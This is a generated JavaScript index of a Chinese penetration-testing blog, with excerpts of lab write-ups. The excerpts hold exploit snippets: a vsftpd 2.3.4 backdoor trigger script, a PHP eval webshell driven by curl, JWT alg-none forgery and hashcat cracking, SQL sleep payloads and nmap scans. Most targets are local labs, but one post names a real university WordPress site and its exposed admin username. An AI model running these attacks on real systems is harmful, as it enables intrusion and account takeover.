/* 由 tools/blog.js 自动生成，请勿手改。新增文章后重新运行构建即可。 */
window.__POSTS__ = [
  {
    "slug": "2026-12-01-kali-74-mysql-attack",
    "title": "课本 7.4：用 Metasploit 打应用服务，我在 Metasploitable2 上重走了一遍",
    "date": "2026-12-01",
    "updated": "2026-12-05",
    "category": "渗透测试",
    "tags": [
      "Metasploit",
      "MySQL",
      "弱口令",
      "Metasploitable2"
    ],
    "excerpt": "课本第 7 章 7.4 讲使用 Metasploit 对应用服务的测试路径。我在 Metasploitable2 的 MySQL 3306 上用协议等价的 Python 脚本完整走了一遍：读握手版本、验证空口令、查 mysql.user 并核对业务库暴露面。",
    "words": 1017,
    "reading": 3,
    "url": "posts/2026-12-01-kali-74-mysql-attack.html",
    "search": "实验目的：复现课本 P170 7.4「使用 Metasploit 对应用程序的攻击」所讲的攻击路径。 系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，MySQL 5.0.51 默认监听 3306 实验工具：Metasploit（课本模块对照）、Python 3 + pymysql（同协议等价复现） ## 实施细节 1、先看课本 7.4 的核心逻辑。第 7 章讲渗透测试执行，7.4 聚焦数据库、Web 这类应用层服务。和找操作系统内核漏洞不同，应用服务测试往往从端口暴露、弱口令和高权限账号切入。 2、明确本次复现思路。本机实验环境没有装 Kali 和 Metasploit，这里按协议等价的方法复现：Metasploit 的 mysql_login 和 mysql_hashdump 底层都是建立 TCP 连接、解析 MySQL 握手包、尝试认证并查询系统表，直接用 Python 的 pymysql 走同一套协议交互，每一步请求和返回反而更透明。 3、先看靶机状态。本地 Metasploitable2（192.168.110.129）的 3306 端口对全网监听，且 root 账号为空口令，正好对应课本这一节的典型场景。 ```text 3306/tcp open mysql MySQL 5.0.51a-3ubuntu5 ``` 4、在 Windows 物理机 PowerShell 里读取 MySQL 握手包，确认服务端主动返回版本号。 ```python import socket s = socket.socket(); s.settimeout(4) s.connect(('192.168.110.129', 3306)) print(s.recv(64)[4:24]) ``` ![](../assets/img/lab/mysql-74-demo.png) 输出： ```text b'\\n5.0.51a-3ubuntu5\\x00\\x08\\x00' ``` 分析：MySQL 建立连接后的初始握手包"
  },
  {
    "slug": "2026-11-29-vsftpd-smiley",
    "title": "笑脸漏洞：vsftpd 2.3.4 里那个真的后门",
    "date": "2026-11-29",
    "updated": "2026-12-05",
    "category": "渗透测试",
    "tags": [
      "vsftpd",
      "后门",
      "CVE-2011-2523",
      "Metasploitable2"
    ],
    "excerpt": "FTP 用户名里带一个笑脸就能拿到 root，听起来像段子，但这是 2011 年真实发生过的事。Metasploitable2 里正好留着这个版本，我把检测脚本和拿 shell 的过程跑了一遍。",
    "words": 793,
    "reading": 2,
    "url": "posts/2026-11-29-vsftpd-smiley.html",
    "search": "实验目的：复现 vsftpd 2.3.4 的笑脸后门（CVE-2011-2523），写一个检测脚本，验证能否直接拿到 root。 系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，上面跑 vsftpd 2.3.4 实验工具：Python 3（socket）、Metasploitable2 ## 实施细节 1、先说背景。2011 年 vsftpd 2.3.4 的源码包被人替换过，里面塞了一段代码，判断用户名或口令里有没有 :) ，有就在 6200 端口 exec 一个 shell。 2、先看服务 banner，确认靶机版本。banner 是服务端建立连接后主动发回的欢迎字符串，常包含软件名和版本号。在 Windows 物理机 PowerShell 里连接本地靶机 `192.168.110.129` 的 21 端口读取回显。 ![](../assets/img/lab/vsftpd-banner.png) ```text 220 (vsFTPd 2.3.4) ``` 分析：版本号直接写在 banner 上。服务默认暴露精确版本，等于帮攻击者省去了指纹猜测这一步。 3、写检测脚本。逻辑只有四步：读 banner 认版本、发带笑脸的用户名、等两秒、连 6200。 ```python import socket import sys import time HOST = sys.argv[1] if len(sys.argv) > 1 else '192.168.110.129' s = socket.create_connection((HOST, 21), timeout=5) banner = s.recv(1024).decode('utf-8', 'ignore').strip() print('banner:', banner) if 'vsftpd 2.3.4' not in banner.lower(): sys.exit('不是这个版本') s.sendall(b'USER test:)\\r"
  },
  {
    "slug": "2026-11-28-zoomeye-recon",
    "title": "ZoomEye 和子域名收集：先有一张资产地图",
    "date": "2026-11-28",
    "updated": "2026-12-05",
    "category": "渗透测试",
    "tags": [
      "ZoomEye",
      "信息收集",
      "子域名",
      "空间测绘"
    ],
    "excerpt": "空间测绘用来盘点目标在公网上的资产分布。这篇用 ZoomEye 查 WordPress 暴露情况，再用被动 DNS 接口把公开子域名做一次归类统计。",
    "words": 1059,
    "reading": 3,
    "url": "posts/2026-11-28-zoomeye-recon.html",
    "search": "实验目的：熟悉空间测绘工具和子域名收集的用法，看清一个域名背后的资产分布。 系统环境：Windows 11，浏览器 + curl；目标为公开可查的域名与站点 实验工具：ZoomEye、curl、hackertarget 被动 DNS 接口 ## 实施细节 1、先弄清楚 ZoomEye 是什么。它是国内的网络空间测绘平台，平台自己定期扫描公网端口并采集服务 banner 存入索引库，查询时读的是平台缓存数据，不直接向目标发包。结果可能有一定延迟，也会受 CDN 影响，但用来做大盘统计和资产初筛很快。 2、在搜索框输 wordpress。返回约 1846 万条，按网站类型筛出来 952 万条。 ![](../assets/img/lab/zoomeye-wordpress.png) 分析：一句话的功夫，全网 WordPress 站点的数量级就摆在眼前了，这是空间测绘最直接的用途。 3、从结果列表里挑一个公开站点做只读暴露面观察（仅查看公开页面，不做任何登录尝试或攻击测试）。选定 ws.qau.edu.pk 的 443 端口查看站点指纹。 4、第一处问题，后台 /wp-login.php 对着公网开着，没有验证码，也没有失败锁定。 ![](../assets/img/lab/zoomeye-wplogin.png) 5、第二处问题，/wp-json/wp/v2/users 这个接口直接把用户列表返回了，JSON 里能读到管理员用户名 idrees。 ![](../assets/img/lab/zoomeye-wpjson.png) 分析：WordPress 从 4.7 开始默认允许匿名读这个接口，很多站装完就没管过。这两条单独看都不算漏洞，合起来就是一条完整路径：先拿到用户名，再去一个不限次数的登录页爆破。真实渗透里这种拼起来才成立的发现，比单个高危更有用。 6、再看子域名收集。在 Windows 物理机 PowerShell 里先用第三方被动 DNS 接口查询公开历史解析记录。 ```powershell curl.exe -s \"https://api.hackertar"
  },
  {
    "slug": "2026-11-27-curl-basics",
    "title": "curl 常用姿势：我平时真会敲的那几条",
    "date": "2026-11-27",
    "updated": "2026-12-05",
    "category": "渗透测试",
    "tags": [
      "curl",
      "HTTP",
      "命令行"
    ],
    "excerpt": "curl 的参数两屏都放不下，真正常用的就那几条。这篇按顺序记一遍我当时敲的命令和原样输出，下次直接抄。",
    "words": 687,
    "reading": 2,
    "url": "posts/2026-11-27-curl-basics.html",
    "search": "实验目的：把 curl 在渗透测试里最常用的几条命令走一遍，每条都记下真实输出。 系统环境：Windows 11，PowerShell 调用 C:\\Windows\\System32\\curl.exe；本机另有皮卡丘靶场跑在 8080 实验工具：curl 8.x ## 实施细节 1、只看响应头。curl 是命令行下的 HTTP 请求工具，加 -I 发 HEAD 请求，只要响应头不要正文。在 Windows 物理机 PowerShell 中执行： ```powershell curl.exe -I https://www.guet.edu.cn ``` 输出： ```text HTTP/1.1 403 Forbidden Server: none Date: Sat, 05 Dec 2026 07:10:47 GMT Content-Type: text/html Connection: keep-alive ``` 分析：这里返回 403 是常见现象，不少 WAF 会直接拦截 HEAD 请求。看到 403 先别判断站点挂了，换成 GET 再测一次。 2、测状态码、响应体积与耗时，并跟随跳转验证最终落点。-o NUL 表示丢弃正文不存盘，-w 按指定模板打印统计，-L 自动跟随 3xx 跳转。 ```powershell curl.exe -s -o NUL -w \"code=%{http_code} size=%{size_download} time=%{time_total}s\\n\" https://www.guet.edu.cn curl.exe -s -L -o NUL -w \"redirect=%{http_code} -> %{url_effective}\\n\" http://www.guet.edu.cn ``` ![](../assets/img/lab/curl-demo.png) 分析：把 -I、-w 和 -L 三条放在同一个 PowerShell 窗口实测，可以看到 HEAD 被挡返回 403，GET 正常返回 200（约 161KB、耗时 0.06"
  },
  {
    "slug": "2026-11-26-webshell-antsword",
    "title": "一句话木马和蚁剑：拿到上传点之后怎么把权限稳住",
    "date": "2026-11-26",
    "updated": "2026-12-05",
    "category": "渗透测试",
    "tags": [
      "一句话木马",
      "蚁剑",
      "文件上传",
      "后渗透"
    ],
    "excerpt": "上传点打通只是第一步，把 payload 换成一句话木马再用蚁剑接上去，才算真正拿到这个目录的读写和执行。这篇记一遍完整流程，也说清楚它为什么防不住。",
    "words": 764,
    "reading": 2,
    "url": "posts/2026-11-26-webshell-antsword.html",
    "search": "实验目的：把文件上传点换成一句话木马，用蚁剑连上去，验证拿到的是目标目录的读写和执行权限。 系统环境：Windows 物理机 + phpStudy（PHP 7.3.4），站点根目录 D:\\phpstudy_pro\\WWW，用内置服务器起在 8080 端口 实验工具：curl、蚁剑（AntSword） ## 实施细节 1、先在站点根目录写一个 shell.php。 ```php ``` 2、拆开看这三部分。$_POST[\"pass\"] 接收名为 pass 的参数，eval 把参数内容当 PHP 代码执行，@ 压掉报错。所以发什么代码，服务器就执行什么。它小到能塞进图片注释段、能塞进伪装过 Content-Type 的文件里，这就是它流行的原因。 3、在 Windows 物理机 PowerShell 里启动本地站点，先用 curl.exe 确认木马正常响应，再开客户端。 ```powershell php -S 0.0.0.0:8080 -t \"D:\\phpstudy_pro\\WWW\" curl.exe -s -X POST --data \"pass=echo 7*7;\" http://127.0.0.1:8080/shell.php ``` 输出： ```text 49 ``` 4、继续在 Windows 物理机查当前执行账号。 ```powershell curl.exe -s -X POST --data \"pass=system('whoami');\" http://127.0.0.1:8080/shell.php ``` 输出： ```text phantom\\phantom ``` 分析：这是 PHP 进程的运行账号。到这里命令执行已经确认，后面接客户端只是把操作做得更顺手。 5、打开蚁剑连上去。URL 填 `http://127.0.0.1:8080/shell.php`，密码填 pass，编码器用默认，双击连接。 ![](../assets/img/lab/antsword-filemanager.png) 6、连接成功后的界面。左侧是目录树，右侧是文件列表"
  },
  {
    "slug": "2026-11-25-pikachu-walkthrough",
    "title": "皮卡丘靶场通关记录：十二个页面，十二行坏代码",
    "date": "2026-11-25",
    "updated": "2026-12-05",
    "category": "渗透测试",
    "tags": [
      "皮卡丘",
      "Web安全",
      "SQL注入",
      "XSS",
      "文件上传"
    ],
    "excerpt": "皮卡丘把常见 Web 漏洞各做了一个页面，页面右边就贴着源码。练完一轮的结论是漏洞几乎都出在同一件事上，把用户输入当成了代码或者 SQL 的一部分。",
    "words": 1478,
    "reading": 4,
    "url": "posts/2026-11-25-pikachu-walkthrough.html",
    "search": "实验目的：把 Pikachu 靶场里的 Web 漏洞逐个打通，看清每个漏洞在源码里错在哪一行，以及应该怎么改。 系统环境：Windows 物理机 + phpStudy（PHP 7.3.4、MySQL 5.7.26），靶场地址 `http://127.0.0.1:8080` 实验工具：浏览器、Burp Suite、蚁剑 ## 实施细节 1、进首页看结构。左边菜单按漏洞类型分栏，点进去右边直接贴着这个页面的源码。这点比 DVWA 方便，动手之前能先看清错在哪一行。 2、暴力破解。登录接口没有失败计数，也没有验证码，同一个账号可以一直试。Burp 挂字典跑一会儿就出结果。 源码在 vul/burteforce/bf_form.php： ```php $sql = \"select * from users where username=? and password=md5(?)\"; $line_pre = $link->prepare($sql); $line_pre->bind_param('ss', $username, $password); if ($line_pre->execute()) { $line_pre->store_result(); if ($line_pre->num_rows > 0) { // 命中就算成功，失败次数不做限制 ``` 分析：SQL 写的是预处理，防住了注入，但缺了登录失败限制，挡在前面的只有口令强度。 改法三条一起上：失败五次锁十分钟、加验证码、口令改用带盐哈希（如 bcrypt）存储。 3、反射型 XSS。message 参数直接拼进页面 HTML，浏览器把它当成脚本标签解析。 ```php // vul/xss/xss_reflected_get.php $html .= \"who is {$_GET['message']},i don't care!\"; ``` 访问 /vul/xss/xss_reflected_get.php?message=alert(1)&submit=submit，脚本立刻执行。 ![](../ass"
  },
  {
    "slug": "2026-10-19-qq-traffic-analysis",
    "title": "抓一次 QQ 的包：TCP、TLS，还有没加密的文件",
    "date": "2026-10-19",
    "updated": "2026-12-05",
    "category": "网络协议",
    "tags": [
      "Wireshark",
      "QQ",
      "TLS",
      "流量分析"
    ],
    "excerpt": "用 Wireshark 抓取自己 QQ 通信流量，依次验证传输层走 TCP 还是 UDP、聊天内容是否加密、传输的文件能否从流量里还原。",
    "words": 1106,
    "reading": 3,
    "url": "posts/2026-10-19-qq-traffic-analysis.html",
    "search": "实验目的：抓取本机 QQ 在 PC 与手机、PC 与 PC 通信过程中的数据包，弄清传输层协议（TCP 还是 UDP）、正文是否加密，以及传输文件能否还原。 系统环境：Windows 物理机，PC 端 QQ 9.x（QQNT 内核）与手机端 QQ 实验工具：Wireshark、tshark、010 Editor、binwalk ## 实施细节 1、打开 Wireshark 开始抓包。QQ 通信端口不固定，捕获过滤器如果只填 port 443 会漏掉直连和媒体流，直接留空全量捕获，后续用显示过滤器筛选。抓包期间给手机发三条文字、一张图片、一个文档，再由手机回传一张图片，停止捕获并保存为 qq.pcapng。 2、排查传输层协议是 TCP 还是 UDP。在 Wireshark 菜单点「统计 -> 会话」，按字节数降序看，排在前面的几乎都是目标端口 443 的 TCP 会话；切到 UDP 标签页，平时只有零星小包，只有 P2P 直连传文件或音视频通话时流量才会明显上涨。 3、确认这些 443 流量确实属于 QQ。TLS（传输层安全协议）握手阶段会在 Client Hello 里携带明文域名字段 SNI，用下面两条显示过滤器筛出 QQ 相关连接。 ```text tls.handshake.type == 1 tls.handshake.extensions_server_name contains \"qq.com\" ``` 分析：PC 端 QQ 9.x 采用 QQNT 架构，登录、拉消息、发文件信令以及手机与 PC 之间的中转传输都走 TCP 443 并套一层 TLS；只有局域网或打洞成功的 P2P 直连传文件、语音视频这类场景才会走高端随机端口的 UDP。老资料常写 QQ 用 UDP 8000，那是早期 OICQ 协议的旧情况。 4、验证聊天内容是明文还是加密。选中一条发往 qq.com 的 TCP 443 流，右键「追踪 -> TCP 流」。流开头是 TLS 握手，之后每条应用数据都以 17 03 03（TLS Application Data 记录头）开头，负载全部是不"
  },
  {
    "slug": "2026-09-27-mlps-2",
    "title": "等保 2.0 到底在要求什么",
    "date": "2026-09-27",
    "updated": "2026-12-05",
    "category": "等保合规",
    "tags": [
      "等保",
      "等级保护",
      "合规",
      "网络安全法"
    ],
    "excerpt": "把 GB/T 22239-2019 和《网络安全法》对着看了一遍，按定级、国标、架构、落地和常见误区的顺序把等保 2.0 捋清楚。",
    "words": 1895,
    "reading": 5,
    "url": "posts/2026-09-27-mlps-2.html",
    "search": "实验目的：结合国家标准 GB/T 22239-2019 和《网络安全法》，理清网络安全等级保护 2.0 的定级规则、防护框架和落地流程。 系统环境：国家标准文本（GB/T 22239-2019、GB/T 22240 等）及《中华人民共和国网络安全法》修订文本 实验工具：标准原文与法规条文对照整理 ## 实施细节 1、先明确等保的法律定位。1994 年《计算机信息系统安全保护条例》首次提出安全等级保护，2007 到 2008 年出台等保 1.0 系列标准。2017 年 6 月 1 日《网络安全法》施行，第二十一条明确实行网络安全等级保护制度，等保从此变成法定义务。2019 年 5 月 13 日 GB/T 22239-2019 发布，同年 12 月 1 日正式实施。 分析：第二十一条第三项直接写了网络日志留存不少于六个月。三级测评里要求的集中审计和六个月日志留存，法律出处就在这里。网上不少笔记把条号记成第二十三条，以法条原文为准是第二十一条。 2、理清五个保护等级。一级是自主保护级，面向小型内部系统，无强制测评周期。二级是指导保护级，常见于 OA、邮件和门户等非核心系统，建议每两年测评一次。三级是监督保护级，覆盖金融、能源、交通、医疗、政务、教育等核心业务，要求每年至少测评一次。四级是强制保护级，面向关键信息基础设施，每年测评一次。五级是专控保护级，用于涉及国家秘密等专门领域。 分析：实际项目集中在二级和三级，三级是明显分水岭，安全管理中心、双因素认证、异地备份和集中审计从三级起变成必选项。 3、看定级怎么算。依据 GB/T 22240，把受侵害客体（公民法人权益、社会秩序与公共利益、国家安全）和侵害程度（一般、严重、特别严重）两个维度交叉判定。业务信息安全和系统服务安全分别定级，结果不同时就高不就低。 分析：定级对象要按业务系统拆分，官网、OA、核心业务和小程序后端各算各的，不能把整个机房笼统算成一个对象。对象划错，后面的备案和整改都会返工。 4、记住五本配套国标各自管什么。GB/T 22239-2019《基本要求》写明应该做到什么，GB/T 25070-2019《安全设"
  },
  {
    "slug": "2026-09-22-p5r-design-notes",
    "title": "斜切、撕纸边、原生转场：几个能复用的 CSS 效果",
    "date": "2026-09-22",
    "updated": "",
    "category": "前端",
    "tags": [
      "CSS",
      "动效",
      "渐进增强"
    ],
    "excerpt": "从《Persona 5 Royal》的界面里拆出来的几个效果——斜切容器、clip-path 撕纸边、多层色块转场。都是纯 CSS，抄走就能用在别的项目上。",
    "words": 1005,
    "reading": 3,
    "url": "posts/2026-09-22-p5r-design-notes.html",
    "search": "P5 的界面一眼能认出来，但它其实不复杂。规则砍到只剩三条，然后每条都做到极端： 1. 只用红、黑、白三种颜色（血条蓝条除外，那是功能性的例外） 2. 所有矩形都是斜的，菜单、卡片、色块，几乎没有一个是正的 3. 标题一律粗、斜、挤，而且经常被当作图形元素贴在背景上 下面这几个效果都是从这套规则里拆出来的，纯 CSS，搬到别的项目上也能用。 ## 斜切容器 最省事的办法是给容器加 `skewX`，同时把子元素反向 skew 回来，这样文字不会被拉斜： ```css .slant { transform: skewX(-12deg); } .slant > * { transform: skewX(12deg); } ``` ## 从左侧铺开的色块 悬停时那块颜色从左边长出来，用的是伪元素加 `scaleX`： ```css .p5-menu__item::before { content: ''; position: absolute; inset: 0; background: linear-gradient(90deg, #E60012, #FF1E56); transform: scaleX(0); transform-origin: left center; transition: transform .34s cubic-bezier(.2, .9, .1, 1); z-index: -1; } .p5-menu__item:hover::before { transform: scaleX(1); } ``` `transform-origin: left center` 是关键，它让色块从左边长出来而不是从中间撑开。改一下就能变成从上、从右、从右下角展开。 ## 撕纸边 不规则缺口的卡片边缘，用 `clip-path` 写一串多边形点就能得到，成本极低： ```css .chamfer { clip-path: polygon( 0 0, calc(100% - 20px) 0, 100% 20px, 100% 100%, 20px 100%, 0 cal"
  },
  {
    "slug": "2026-09-21-jwt-privesc-chain",
    "title": "JWT 提权：拿到普通账号之后怎么往上走",
    "date": "2026-09-21",
    "updated": "",
    "category": "CTF",
    "tags": [
      "JWT",
      "权限绕过",
      "Web安全"
    ],
    "excerpt": "手里有个普通账号，但 flag 在管理员接口后面。这时候 JWT 通常是最短的那条路，而且攻击顺序很重要——别一上来就爆破密钥。",
    "words": 825,
    "reading": 2,
    "url": "posts/2026-09-21-jwt-privesc-chain.html",
    "search": "CTF 里经常出现这种局面：拿到一个普通账号，但想要的东西在管理员接口后面。JWT 往往是最近的那条路。 ## 先看清楚手里这个东西 JWT 是三段 Base64URL，用点分开： ``` eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9.xxxxx ``` 前两段直接解码： ```json {\"alg\":\"HS256\",\"typ\":\"JWT\"} {\"user\":\"alice\",\"role\":\"user\"} ``` `role` 已经写得很明白了。改它就行，前提是你有密钥。 ## 攻击顺序 按成本从低到高试，别一上来就爆破。 ### 1. alg 改成 none 把 header 的算法改成 `none`，签名段清空： ``` eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoiYWRtaW4ifQ. ``` 结尾那个点要留着。不少老库看到 `alg: none` 就直接跳过验签。现在这么做的服务少了，但试一次只要 30 秒。 ### 2. 爆破弱密钥 服务用 HS256（对称密钥）的时候，密钥就是唯一防线。人的密码习惯会在这里暴露无遗。 ```bash echo 'eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWxpY2UifQ.xxxxx' > jwt.txt hashcat -m 16500 jwt.txt rockyou.txt ``` **字典里一定要有纯数字。** 我用 rockyou 跑了一小时没结果，换成一个 `0-999999` 的数字字典，第 43 个就中了，密钥是 `123456`。设密钥的时候人普遍懒得想。 ```bash seq 0 999999 > nums.txt hashcat -m 16500 jwt.txt nums.txt ``` ### 3. 算法混淆 RS256 → HS256 服务用 RS256（非对称）签名时，公钥可"
  },
  {
    "slug": "2026-09-20-sqlmap-blind-tuning",
    "title": "sqlmap 抽不出数据时，按这个顺序排查",
    "date": "2026-09-20",
    "updated": "",
    "category": "渗透测试",
    "tags": [
      "SQL注入",
      "sqlmap",
      "盲注"
    ],
    "excerpt": "确认有注入但 sqlmap 跑不出东西，多数时候不是目标的问题，是请求包或参数的写法有问题。下面是我不按顺序试就会绕远路的一套流程。",
    "words": 777,
    "reading": 2,
    "url": "posts/2026-09-20-sqlmap-blind-tuning.html",
    "search": "用过 sqlmap 的人大概都遇到过这种情况：明明手工测出来有注入，丢给 sqlmap 却什么都不出。大部分时候问题不在目标身上，在你的请求包或者参数上。 ## 第一步：先证明不用 sqlmap 也能通 这一步很多人跳过，但它最省时间。手工发一个正常请求，确认三件事： - 目标还活着，响应时间正常 - 你带的 Cookie 和 Header 还有效 - 参数名没写错 手工都通不了，sqlmap 更不可能通。花 30 秒能省掉后面半小时。 ## 第二步：确认是不是真注入 `not vulnerable` 有两种可能：真的没有，或者探测被拦了。 区分办法是手工构造一个必定生效的请求。时间盲注的话，在授权目标上发一个 `?id=1' AND SLEEP(5)-- -`，看是不是真的慢了 5 秒。没慢就说明： - 参数的位置不对，可能在 Cookie 或 Header 里 - WAF 把 `SLEEP` 拦了 - 数据库不是 MySQL ## 第三步：请求包本身的问题 这一类最容易被忽略，而且症状特别像\"目标有问题\"。 **HTTP/2 的请求行要降级。** 从浏览器或 Burp 里复制的包如果是 HTTP/2，开头长这样： ``` :method: GET :path: /api/user?id=1 :authority: example.com ``` sqlmap 不认这种格式，要改回 HTTP/1.1 的写法： ``` GET /api/user?id=1 HTTP/1.1 Host: example.com ``` **用 `-r` 比 `-u` 稳。** 从 Burp 里 Save item 出来的请求包带着完整的 Header、Cookie、body，自己用 `-u` 拼少一截，sqlmap 就可能走到别的分支上去。 **改过请求包就要 `--flush-session`。** sqlmap 会把探测结果缓存到 `~/.sqlmap/output//`，改了参数没清缓存，它直接读旧结论，你会觉得\"改了跟没改一样\"。 ```bash sqlmap -r req.tx"
  },
  {
    "slug": "2026-09-19-ctf-postmortem",
    "title": "打完一场比赛之后该做什么",
    "date": "2026-09-19",
    "updated": "2026-09-22",
    "category": "CTF",
    "tags": [
      "CTF",
      "复盘",
      "方法论"
    ],
    "excerpt": "比赛结束就关电脑，是最亏的做法。复盘不是写作文，是把「当时为什么卡住」翻译成下次能直接用的东西。",
    "words": 1008,
    "reading": 3,
    "url": "posts/2026-09-19-ctf-postmortem.html",
    "search": "如果没有强制要求，大多数人打完比赛就散了。问题是一场比赛里真正学到的东西，大概 90% 会在一周内忘干净，剩下的只有「我好像做过一道这样的题」这种模糊印象。 所以判断一篇复盘合不合格，只有一个标准：三个月后的自己能不能靠它把同类型的题再做出来。 按这个标准，下面这些写法都不合格： | 写法 | 问题 | | --- | --- | | 只贴 flag 和 payload | 没有思路，换个题就废 | | 照着官方题解倒着抄一条干净路径 | 你没走过这条路，下次还是走不出来 | | 写「这里过滤了空格所以用 `/**/` 绕过」 | 没说你是怎么发现被过滤的 | | 长篇大论的情绪记录 | 三个月后你自己都不想看 | ## 一、还原时间线 这一步最烦，但最重要。打开比赛的聊天记录、提交记录、终端 history，把时间线拉出来： ``` 00:00 开题，扫了一遍，Web 有两道 00:15 第一题看出是 SQLi，但手工测了十分钟没进展 00:25 上 sqlmap，跑了两分钟没结果，以为 WAF 挡了 00:40 换去啃第二题，卡在登录逻辑 01:10 回来手工测第一题，发现是过滤了逗号（不是我猜的空格） 01:35 出 flag 02:00 第二题始终没出来 ``` 要的不是结论，是你当时以为的是什么。上面这段里真正值钱的是 `00:25` 那行，「以为 WAF 挡了」是个错误判断，它直接让你浪费了 15 分钟还绕了远路。 这种事不写下来，下次还会犯。 ## 二、给卡点分类 时间线上每个超过 10 分钟的卡点，都归到下面五类之一。分类这个动作本身就是在诊断。 | 类型 | 表现 | 下次怎么防 | | --- | --- | --- | | 知识缺口 | 完全不知道这个漏洞或算法是什么 | 补理论，写进知识清单 | | 工具不熟 | 知道要干什么，但命令敲不对 | 把命令固化成脚本，写进速查表 | | 思路错误 | 方向选错了，白走一大段 | 记下「错误的判断依据」，这才是重点 | | 时间分配 | 在一道低分题上耗太久 | 设一个强制换题的时间阈值 | | 环境问"
  },
  {
    "slug": "2026-09-17-web-recon-order",
    "title": "拿到授权目标之后，先按这个顺序收集信息",
    "date": "2026-09-17",
    "updated": "",
    "category": "渗透测试",
    "tags": [
      "信息收集",
      "nmap",
      "流程"
    ],
    "excerpt": "别急着丢 payload。按固定顺序把信息过一遍，后面能省掉一半返工。顺序错了，你会一直在补前面漏掉的东西。",
    "words": 1161,
    "reading": 3,
    "url": "posts/2026-09-17-web-recon-order.html",
    "search": "## 第 0 步：确认范围 这一步跳过，后面全是白干。 动手之前先回答四个问题，写下来，别只在脑子里过： - 资产范围：哪些 IP、哪些域名、哪些子域算数 - 时间窗口：允许在什么时间段测 - 禁止动作：能不能做拒绝服务类测试，能不能跑自动化爆破 - 联系人：出问题找谁，多久内必须报 范围外的东西，看得见也不要碰。这不是胆小，实战里客户最在意的就是这个。 > 下面命令里的地址都是靶场示例（`10.10.10.x` / `127.0.0.1`）。想换到真实目标上，前提是第 0 步已经确认过范围。 ## 第 1 步：被动收集 先从公开信息里把轮廓拼出来。这一步不碰目标，不会在对方日志里留下任何记录。 | 目标 | 手段 | | --- | --- | | 域名归属 | `whois`、备案信息 | | 子域名 | 证书透明日志（crt.sh 之类）、被动 DNS | | 历史入口 | Wayback Machine 的历史快照 | | 泄露信息 | GitHub 搜索、公开的配置文件 | | 技术栈线索 | 招聘信息、公开文档里提到的技术 | 历史快照特别值钱。已经不挂在首页上的旧接口、旧后台路径，很多还活着，而且没人维护。这是被动阶段能找到的最实用的东西。GitHub 上的密钥泄露同理，不过搜到之后先确认是不是真能用，别直接写进报告。 ## 第 2 步：端口扫描，分三层做 最常见的做法是一条命令梭哈，`nmap -sV -sC -p- -T4` 一路跑到底。结果就是慢得离谱，还容易被流量设备盯上。 拆成三层会快很多： ```bash # 第一层：先看常见端口，30 秒内出结果 nmap -sS -T4 --top-ports 100 10.10.10.10 # 第二层：全端口，只看开不开，不做指纹 nmap -sS -p- --min-rate 2000 -n 10.10.10.10 # 第三层：只对已确认开放的端口做深挖 nmap -sV -sC -p 22,80,443,8080 10.10.10.10 ``` 第一层的意义是让你马上知道这是台什么机器，同时可以并行去"
  },
  {
    "slug": "2026-06-01-lab-setup",
    "title": "靶场怎么搭：三条路，我踩过的坑",
    "date": "2026-06-01",
    "updated": "2026-12-05",
    "category": "靶场搭建",
    "tags": [
      "靶场",
      "Docker",
      "环境搭建"
    ],
    "excerpt": "搭本地渗透测试靶场常见有 Docker、phpStudy 和虚拟机三条路，把各自部署步骤、常见报错和合法练习边界记成一份操作清单。",
    "words": 864,
    "reading": 3,
    "url": "posts/2026-06-01-lab-setup.html",
    "search": "实验目的：在本地搭建可随时重置的 Web 与系统渗透测试靶场，掌握 Docker、phpStudy 和 VMware 虚拟机三种部署方式及常见排错方法。 系统环境：Windows 11 物理机，Docker Desktop（WSL2）、phpStudy、VMware Workstation 实验工具：Docker、phpStudy、VMware、PowerShell ## 实施细节 1、先按用途选部署方式。Docker 上手最快、环境隔离好，适合跑 DVWA 和 sqli-labs 这类单个漏洞靶场；phpStudy 适合习惯 Windows、需要直接看 PHP 源码和改配置时用；VMware 导入 VulnHub 或 Metasploitable2 镜像适合练完整渗透链路，包含主机发现、端口扫描、拿壳和提权。 2、用 Docker 搭建 DVWA 和 sqli-labs。Windows 上先开启 WSL2 并启动 Docker Desktop，在 Windows 物理机 PowerShell 里依次拉取并启动容器。 ```powershell docker pull vulnerables/web-dvwa docker run -d --name dvwa -p 8081:80 vulnerables/web-dvwa docker pull acgpiano/sqli-labs docker run -d --name sqli -p 8082:80 acgpiano/sqli-labs ``` 3、初始化 DVWA。浏览器打开 `http://127.0.0.1:8081`，默认账号密码为 admin / password。登录后先点左侧 Setup / Reset DB 里的 Create / Reset Database 建库，否则各模块都会报数据库连接失败；再到 DVWA Security 里把默认安全级别从 impossible 改成 low。 分析：容器删除后内部数据会清空，如果想保留练习记录可以挂数据卷，日常起停和排错记住四条命令就行。 ```pow"
  }
];
